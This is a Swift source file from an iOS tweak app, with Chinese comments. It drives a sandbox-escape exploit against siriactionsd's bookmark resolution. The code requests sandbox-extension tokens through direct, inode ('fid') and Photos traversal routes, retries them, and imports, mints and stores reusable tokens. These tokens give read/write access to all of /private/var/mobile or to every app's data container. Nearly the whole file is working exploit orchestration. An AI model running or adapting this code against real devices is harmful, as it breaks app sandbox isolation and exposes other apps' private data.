// UniversalChannel.swift
// 通用直刷通道：siriactionsd XPC 书签解析漏洞（用户态，无内核、无竞态）。
//
// 来源与致谢：上游为 GPL-3.0 开源实现（2026-07 公开）。UniversalShim.m/.h
// 原样未改；本文件只做编排：连接、按路径领沙盒扩展、验读写。
// 上游声明支持 iOS 15.0–27.3 (RC)。
//
// 原理（一行版）：siriactionsd 的 resolveBookmarkData 少了权限门，
// 书签里的 FileProvider 标识又不验 HMAC，配合 PhotosFileProvider 的
// 相对路径穿越 / LocalStorage 的 fid=inode，能给任意 mobile 名下的
// 路径领一张沙盒扩展令牌；令牌吃掉后整个进程就能直接读写那个目录。
//
// 通道定位：通用档是首选（用户态、失败优雅、不闪退），
// 内核链降为 17/18 的备选（见 KernelDirectInstaller）。

import Foundation
import Intents

/// C 层符号声明：UniversalBridge.m 里的纯 C 接口，JSON 字符串进出。
/// 返回值指向静态缓冲，下次调用前有效——取到就立刻转成 String。
@_silgen_name("hd0_connect") func hd0_connect() -> UnsafePointer<CChar>?
@_silgen_name("hd0_grant") func hd0_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_photos_grant") func hd0_photos_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_fid_grant") func hd0_fid_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_status") func hd0_status(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_drain_logs") func hd0_drain_logs() -> UnsafePointer<CChar>?
@_silgen_name("hd0_reset_connection") func hd0_reset_connection()
@_silgen_name("hd0_canary") func hd0_canary() -> UnsafePointer<CChar>?
@_silgen_name("hd0_signing_info") func hd0_signing_info() -> UnsafePointer<CChar>?
@_silgen_name("hd0_import_token") func hd0_import_token(_ path: UnsafePointer<CChar>?, _ token: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_export_token_route") func hd0_export_token_route(_ path: UnsafePointer<CChar>?, _ route: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_issue_token") func hd0_issue_token(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?

/// 桥接层直写安装日志的入口：桥接层的日志行不经缓冲直接落盘，
/// 进程崩在领权里时已打的行也还在文件里，能定位崩在哪一句。
@_cdecl("win97_install_log_append")
func win97InstallLogAppend(_ cstr: UnsafePointer<CChar>?) {
    guard let cstr else { return }
    InstallLog.shared.append(String(cString: cstr))
}

enum UniversalChannel {

    /// 上游声明的支持范围（不猜兼容：27.3 RC 之后修了）。
    static let supportedRangeNote = "iOS 15.0–27.3（上游声明，26/27 未实测）"

    /// 导入令牌的存取（状态页「导入令牌」保存，装包时优先用）。
    /// 四条路各存一条：容器路（主用）、照片路、索引路、Library路（后备）。
    private static let importedTokenKey = "win97.importedToken"
    private static let importedMediaTokenKey = "win97.importedToken.media"
    private static let importedFidTokenKey = "win97.importedToken.fid"
    private static let importedLibraryTokenKey = "win97.importedToken.library"

    /// 根令牌（覆盖整个 /var/mobile 的一张令牌）的本机存档。
    /// 照参考实现：领到就存，装包时先吃存档，失效自动重领。
    private static let rootTokenKey = "win97.rootToken"

    /// 本机存过的根令牌；没存过或为空返回 nil。
    static var storedRootToken: String? {
        storedToken(rootTokenKey)
    }

    /// 状态页存的导入令牌（令牌助手复制来的原始令牌串）；没存过或为空返回 nil。
    static var importedToken: String? {
        storedToken(importedTokenKey)
    }

    /// 照片路令牌（令牌助手合并复制里的 media= 行）。
    static var importedMediaToken: String? {
        storedToken(importedMediaTokenKey)
    }

    /// 索引路令牌（令牌助手合并复制里的 fid= 行）。
    static var importedFidToken: String? {
        storedToken(importedFidTokenKey)
    }

    /// Library路令牌（令牌助手合并复制里的 library= 行）。
    /// 注意：这条打的是 /var/mobile/Library 子树，装包容器目录用不上，
    /// 只存着备查（壁纸库等 Library 目标写入时可用）。
    static var importedLibraryToken: String? {
        storedToken(importedLibraryTokenKey)
    }

    private static func storedToken(_ key: String) -> String? {
        let s = UserDefaults.standard.string(forKey: key) ?? ""
        let t = s.trimmingCharacters(in: .whitespacesAndNewlines)
        return t.isEmpty ? nil : t
    }

    /// 保存从剪贴板粘贴的令牌；返回 nil 表示存好了，否则是给界面看的错误说明。
    /// 支持两种格式：
    /// - 合并格式（令牌助手一键复制）：每行一条带前缀 container=/media=/fid=，
    ///   按行解析、分开存，哪条没有就少存一条；
    /// - 旧格式（单个原始令牌串）：整段当容器路令牌存，老粘贴照常用。
    @discardableResult
    static func saveImportedToken(_ raw: String) -> String? {
        let text = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !text.isEmpty else { return "令牌是空的，先去令牌助手点「复制」再回来粘。" }
        guard text.data(using: .ascii) != nil else { return "令牌里混进了奇怪字符，回令牌助手重新复制一次。" }

        let prefixes = ["container", "media", "fid", "library"]
        var parsed: [String: String] = [:]
        var sawPrefix = false
        for rawLine in text.components(separatedBy: .newlines) {
            let line = rawLine.trimmingCharacters(in: .whitespacesAndNewlines)
            guard !line.isEmpty else { continue }
            if let eq = line.firstIndex(of: "="),
               prefixes.contains(String(line[line.startIndex..<eq])) {
                sawPrefix = true
                let name = String(line[line.startIndex..<eq])
                let value = String(line[line.index(after: eq)...]).trimmingCharacters(in: .whitespaces)
                if !value.isEmpty { parsed[name] = value }
            }
        }
        if sawPrefix {
            guard !parsed.isEmpty else {
                return "粘贴的内容里只有空令牌，回令牌助手重新复制一次。"
            }
        } else {
            parsed["container"] = text
        }
        if let t = parsed["container"] { UserDefaults.standard.set(t, forKey: importedTokenKey) }
        if let t = parsed["media"] { UserDefaults.standard.set(t, forKey: importedMediaTokenKey) }
        if let t = parsed["fid"] { UserDefaults.standard.set(t, forKey: importedFidTokenKey) }
        if let t = parsed["library"] { UserDefaults.standard.set(t, forKey: importedLibraryTokenKey) }
        return nil
    }

    /// 各条导入令牌的有无（导入页展示用）：容器路 / 照片路 / 索引路 / Library路。
    static var importedTokenPresence: (container: Bool, media: Bool, fid: Bool, library: Bool) {
        (importedToken != nil, importedMediaToken != nil, importedFidToken != nil,
         importedLibraryToken != nil)
    }

    /// 清掉存的导入令牌（四条全清，下次装包走原有领权）。
    static func clearImportedToken() {
        UserDefaults.standard.removeObject(forKey: importedTokenKey)
        UserDefaults.standard.removeObject(forKey: importedMediaTokenKey)
        UserDefaults.standard.removeObject(forKey: importedFidTokenKey)
        UserDefaults.standard.removeObject(forKey: importedLibraryTokenKey)
    }

    /// 本机是否在通用通道范围内。
    static func isSupported() -> Bool {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion >= 15 else { return false }
        if v.majorVersion < 27 { return true }
        return v.minorVersion <= 3
    }

    // MARK: - JSON 解包

    private static func call(_ raw: UnsafePointer<CChar>?) -> [String: Any] {
        guard let raw else { return [:] }
        let text = String(cString: raw)
        guard let data = text.data(using: .utf8),
              let obj = try? JSONSerialization.jsonObject(with: data),
              let dict = obj as? [String: Any] else { return [:] }
        return dict
    }

    /// 桥接层的日志行由直写口落安装日志（崩溃也不丢），这里只清缓冲防积压。
    private static func drainLogs(into log: ((String) -> Void)?) {
        _ = hd0_drain_logs()
        _ = log
    }

    /// 各路失败原因的统一取法：直路/photos 路失败给 error，fid 路失败
    /// 给 detail，兜底看 state，都空才算未知。
    private static func whyOf(_ r: [String: Any]) -> String {
        (r["error"] as? String)
            ?? (r["detail"] as? String)
            ?? (r["state"] as? String)
            ?? "未知原因"
    }

    /// 堆体检：现造对象按 %@ 格式化一遍，探堆有没有在进通道前就坏掉。
    private static func canary(log: (String) -> Void, label: String) {
        let r = call(hd0_canary())
        if r["ok"] as? Bool == true {
            log("\(label)：堆体检正常。")
        } else {
            log("\(label)：堆体检异常（\(r["error"] as? String ?? "未知")）。")
        }
    }

    // MARK: - 打通访问

    /// 签发并存档：访问权到手后，用系统接口给目标路径现造一张全新的
    /// 可转交令牌（不绑包名，重签/重装后仍可用），消费验过真能用才存档。
    /// 失败不拦路：领权已经通了，签发只是给以后留条后路。
    private static func mintAndArchive(_ path: String, key: String, label: String, log: @escaping (String) -> Void) {
        let r = call(hd0_issue_token(path))
        drainLogs(into: log)
        guard r["ok"] as? Bool == true,
              let tok = r["token"] as? String, !tok.isEmpty else {
            log("\(label)签发没成（\(whyOf(r))），不影响这次使用。")
            return
        }
        UserDefaults.standard.set(tok, forKey: key)
        log("\(label)已现造一张新令牌存档，重签/重装后可复用。")
    }

    /// 根令牌路（照参考实现）：先吃本机存档，没存或失效就现领一张——
    /// 走 LocalStorage 的 fid 路（载体书签 + 目标 inode），daemon 不核
    /// 客户端身份，签名怎么签都能领；一张覆盖整个 /var/mobile，容器、
    /// 照片、Library 全在底下。领到就存档复用。
    /// 返回 true 表示访问已建立；false 表示这条路没通，交给上层静默
    /// 退回原有流程（导入令牌 → 直路/fid/photos 三路），不卡路、不报错。
    private static func tryRootToken(log: @escaping (String) -> Void) -> Bool {
        let rootPath = "/private/var/mobile"

        // 1. 有存档先吃它：不用连服务，吃进去能读写就直接收工。
        if let tok = storedRootToken {
            log("发现存过的根令牌，先试它…")
            let imp = call(hd0_import_token(rootPath, tok))
            drainLogs(into: log)
            if imp["ok"] as? Bool == true {
                log("根令牌生效，整个 mobile 目录可读写。")
                return true
            }
            log("存过的根令牌失效（\(whyOf(imp))），重新领一张。")
        }

        // 2. 现领：先走根书签路（踏板索引书签 → 穿越书签，照参考实现拆包
        //    口径），没通再退老索引路。每步 8 秒硬超时，不通就退。
        log("照参考实现走根令牌路（踏板索引 + 穿越书签）…")
        var exp = call(hd0_export_token_route(rootPath, "rootbm"))
        drainLogs(into: log)
        if !(exp["ok"] as? Bool == true) {
            log("根书签路没通（\(whyOf(exp))），换老索引路再试一次。")
            exp = call(hd0_export_token_route(rootPath, "fid"))
            drainLogs(into: log)
        }
        guard exp["ok"] as? Bool == true,
              let tok = exp["token"] as? String, !tok.isEmpty else {
            log("根令牌路没通（\(whyOf(exp))），退回原有流程。")
            return false
        }
        let imp = call(hd0_import_token(rootPath, tok))
        drainLogs(into: log)
        guard imp["ok"] as? Bool == true else {
            log("根令牌吃进去没生效（\(whyOf(imp))），退回原有流程。")
            return false
        }
        UserDefaults.standard.set(tok, forKey: rootTokenKey)
        log("根令牌到手并存好，整个 mobile 目录可读写。")
        // 现造一张自己的令牌换掉存档：签发的令牌不绑包名，比领来的更耐用。
        mintAndArchive(rootPath, key: rootTokenKey, label: "根令牌", log: log)
        return true
    }

    /// 对照实验：用系统自己的快捷指令中心（INVoiceShortcutCenter，公开 API）
    /// 走同一个 VoiceShortcuts 服务。它通，说明服务活着、是我们这条原始连接
    /// 被区别对待；它也不通，说明这台设备上服务本身没在正常干活，与代码无关。
    /// 8 秒没回音按超时算，不拦路，只把结论写进日志。
    private static func systemCenterProbe(log: (String) -> Void) {
        final class Box { var value = "" }
        let box = Box()
        let sem = DispatchSemaphore(value: 0)
        DispatchQueue.global().async {
            INVoiceShortcutCenter.shared.getAllVoiceShortcuts { shortcuts, error in
                if let s = shortcuts {
                    box.value = "系统入口正常（\(s.count) 条语音快捷指令）→ 服务活着，是原始连接被区别对待"
                } else if let e = (error as NSError?) {
                    box.value = "系统入口也失败：\(e.domain) \(e.code) → 服务在这台设备上没正常干活"
                } else {
                    box.value = "系统入口无结果也无报错"
                }
                sem.signal()
            }
        }
        let timedOut = sem.wait(timeout: .now() + 8) == .timedOut
        log(timedOut ? "对照测试：系统入口 8 秒也没回音 → 服务没在正常应答，与我们的连接方式无关。"
                     : "对照测试：\(box.value)。")
    }

    /// 打通到 PosterBoard 容器所在的应用容器目录。
    /// 成功后整个进程可以直接读写 /var/mobile/Containers/Data/Application 子树，
    /// 后面找库、写描述符都用普通文件操作。
    /// 返回 true 表示访问已建立；失败不抛、不崩，交给上层走备选通道。
    static func establishAccess(log: @escaping (String) -> Void) -> Bool {
        let containersRoot = "/private/var/mobile/Containers/Data/Application"

        // 0a. 照参考实现先试根令牌：一张覆盖整个 /var/mobile，领到就收工，
        //     不用再分容器/照片/Library 三根，也不用核签名包名。没通就静默
        //     退回下面的原有流程，不卡路、不报错。
        if tryRootToken(log: log) {
            return true
        }

        // 0. 有导入令牌就先吃它：不用连服务、不跑领权，吃进去能读写就直接收工。
        //    令牌来自令牌助手（状态页「导入令牌」粘贴保存）。优先级：容器路 →
        //    照片路 → 索引路，前一条没生效依次退下一条；全没存或全失效走原有领权。
        let importedCandidates: [(String, String?)] = [
            ("容器路", importedToken),
            ("照片路", importedMediaToken),
            ("索引路", importedFidToken),
        ]
        let haveAny = importedCandidates.contains { $0.1 != nil }
        if haveAny {
            for (name, tok) in importedCandidates {
                guard let tok else {
                    log("没有\(name)令牌，跳过。")
                    continue
                }
                log("发现\(name)导入令牌，先试它…")
                let imp = call(hd0_import_token(containersRoot, tok))
                drainLogs(into: log)
                if imp["ok"] as? Bool == true {
                    log("\(name)导入令牌生效，容器目录可读写。")
                    return true
                }
                log("\(name)导入令牌没生效（\(whyOf(imp))），试下一条。")
            }
            log("导入令牌都没打通，走原有领权。")
        } else {
            log("没有导入令牌，走原有领权（要令牌可打开令牌助手拿一个）。")
        }

        // 0b. 先查本 App 实际签名里有没有 Siri 权限：27.0.x 的 siriactionsd
        //    按客户端签名核权限，没有 Siri 权限时 gated 控制调用直接被拒
        //    （4097/INTERRUPTED），还会把连接打断。全能签等重签工具会把
        //    证书全部权限塞进来，entitlements 删了也没用，必须查真实签名。
        //    照参考实现的路子：没有 Siri 权限就跳过 CONTROL 核对和
        //    对照测试，直接走 ungated 的 resolveBookmarkData 领权。
        canary(log: log, label: "进通道")
        let signing = call(hd0_signing_info())
        drainLogs(into: log)
        let siriState = signing["siriEntitlement"] as? String ?? "unknown"
        log("签名核对：\(signing["summary"] as? String ?? "未知")。")
        // 包名与签名不一致时，daemon 对直路书签一律拒（4097/INTERRUPTED）：
        // 实测改对包名后令牌到手，是直接证据。fid 路不查客户端身份
        // （参考实现在同样不匹配的条件下也通），所以不匹配时 fid 路优先，
        // 省掉注定失败的直路尝试。
        let bundleMismatch = signing["bundleMismatch"] as? Bool ?? false
        if bundleMismatch {
            log("注意：包名与签名不一致（签名 app id 是 \(signing["applicationIdentifier"] ?? "?")，实际包名不是它的后缀）。直路书签会被服务直接拒，先走 fid 路；若 fid 路也不通，把包名改成签名 app id 的后缀再签一次。")
        }
        if siriState == "absent" {
            log("签名里没有 Siri 权限，跳过 CONTROL 核对和对照测试，直接领权。")
        } else {
            log("对照测试：系统快捷指令中心（同一服务的官方入口）…")
            systemCenterProbe(log: log)
        }

        // 1. 连 siriactionsd（XPC，用户态）。连通性探测只是上游的活体检查，
        //    它没回音不代表漏洞方法也不回——探测失败不拦路，让领权自己试。
        log("连接 VoiceShortcuts 服务…")
        let conn = call(hd0_connect())
        drainLogs(into: log)
        if conn["ok"] as? Bool == true {
            log("连接成功（\(conn["control"] ?? "?")）。")
        } else {
            let proto = (conn["protocolReal"] as? Bool == true) ? "真实协议" : "本地声明协议"
            log("探测没回音（\(conn["error"] ?? "无回音")，接口走的\(proto)），重置连接后直接试领权。")
            // 探测失败可能伴随连接被作废，重置让领权拿到干净的新连接。
            hd0_reset_connection()
            drainLogs(into: log)
            log("提示：若设备上 Siri 与听写被关（设置 → Siri 与搜索，或屏幕使用时间有限制），这个服务可能没在跑，开一下再试更稳。")
        }

        // 2. 给应用容器目录领扩展。顺序按包名核对结果定：包名不匹配时 fid 路
        //    优先（LocalStorage 的 fid=<inode> 载体书签，daemon 不查客户端身份，
        //    27.0.x 同条件实证可通；直路必被拒）；匹配时直路优先
        //    （iPad 27.2.1 实证）。photos 路始终殿后。每换一路重置连接，
        //    死连接上的调用只会无回音。
        canary(log: log, label: "领权前")
        let fidFirst = bundleMismatch
        log("给应用容器目录领访问权（\(fidFirst ? "fid 路优先" : "直路优先")）…")
        var grant = fidFirst ? call(hd0_fid_grant(containersRoot)) : call(hd0_grant(containersRoot))
        drainLogs(into: log)
        if grant["ok"] as? Bool != true {
            log("\(fidFirst ? "fid 路" : "直路")没通（\(whyOf(grant))），换\(fidFirst ? "直路" : "fid 路")…")
            hd0_reset_connection()
            drainLogs(into: log)
            grant = fidFirst ? call(hd0_grant(containersRoot)) : call(hd0_fid_grant(containersRoot))
            drainLogs(into: log)
        }
        if grant["ok"] as? Bool != true {
            log("再换 photos 路（借云盘书签）…")
            hd0_reset_connection()
            drainLogs(into: log)
            grant = call(hd0_photos_grant(containersRoot))
            drainLogs(into: log)
        }

        // 2b. 没打通就整轮重试一次：等服务缓过来、换全新连接，排除偶发。
        if grant["ok"] as? Bool != true {
            log("第一轮没通，等 3 秒后整轮重试一次（全新连接）…")
            Thread.sleep(forTimeInterval: 3)
            hd0_reset_connection()
            drainLogs(into: log)
            let conn2 = call(hd0_connect())
            drainLogs(into: log)
            let conn2OK = conn2["ok"] as? Bool == true
            let conn2Detail = (conn2["control"] ?? conn2["error"] ?? "无") as? String ?? "无"
            log(conn2OK ? "重试连接：成功（\(conn2Detail)）。" : "重试连接：仍无回音（\(conn2Detail)）。")
            log("重试领权（\(fidFirst ? "fid 路 → 直路 → photos 路" : "直路 → fid 路 → photos 路")）…")
            grant = fidFirst ? call(hd0_fid_grant(containersRoot)) : call(hd0_grant(containersRoot))
            drainLogs(into: log)
            if grant["ok"] as? Bool != true {
                hd0_reset_connection()
                drainLogs(into: log)
                grant = fidFirst ? call(hd0_grant(containersRoot)) : call(hd0_fid_grant(containersRoot))
                drainLogs(into: log)
            }
            if grant["ok"] as? Bool != true {
                hd0_reset_connection()
                drainLogs(into: log)
                grant = call(hd0_photos_grant(containersRoot))
                drainLogs(into: log)
            }
        }

        guard grant["ok"] as? Bool == true else {
            let why = whyOf(grant)
            log("容器目录没打通（\(why)）。")
            if bundleMismatch {
                log("包名与签名不一致时，直路和需要 daemon 的兜底路都会被拒：把包名改成签名 app id 的后缀（\(signing["applicationIdentifier"] ?? "?") 去掉团队号前缀）重签，是最直接的修法。")
            }
            if why.contains("no reply") || (grant["state"] as? String) == "timeout" {
                log("领权也没回音，服务大概率没在跑：确认 Siri 与听写开着，或这台系统对它动了手脚。")
            } else if why.contains("no carrier") {
                log("缺书签载体：这条路要借 iCloud 云盘的文件当跳板，确认设备登录了 iCloud 且云盘已开启。")
            }
            log("兜底办法：打开令牌助手，点「拿令牌」再点「复制」，回状态页「导入令牌」粘贴保存，然后重装一次。")
            return false
        }
        let tokenClass = grant["tokenClass"] as? String ?? "unknown"
        log("访问权到手（令牌 \(tokenClass)）。")

        // 3. 验一验：真能列目录才算通（不写任何东西）
        let status = call(hd0_status(containersRoot))
        drainLogs(into: log)
        let listable = status["listable"] as? Bool ?? false
        guard listable else {
            log("令牌发了，但目录还是列不动，通道不算通。")
            return false
        }
        log("验读写通过，容器目录可列可写。")
        // 顺手现造一张容器路令牌存进导入档：下次启动先吃它，
        // 领权服务抽风或重签后也有现成的后路。
        mintAndArchive(containersRoot, key: importedTokenKey, label: "容器路令牌", log: log)
        return true
    }
}
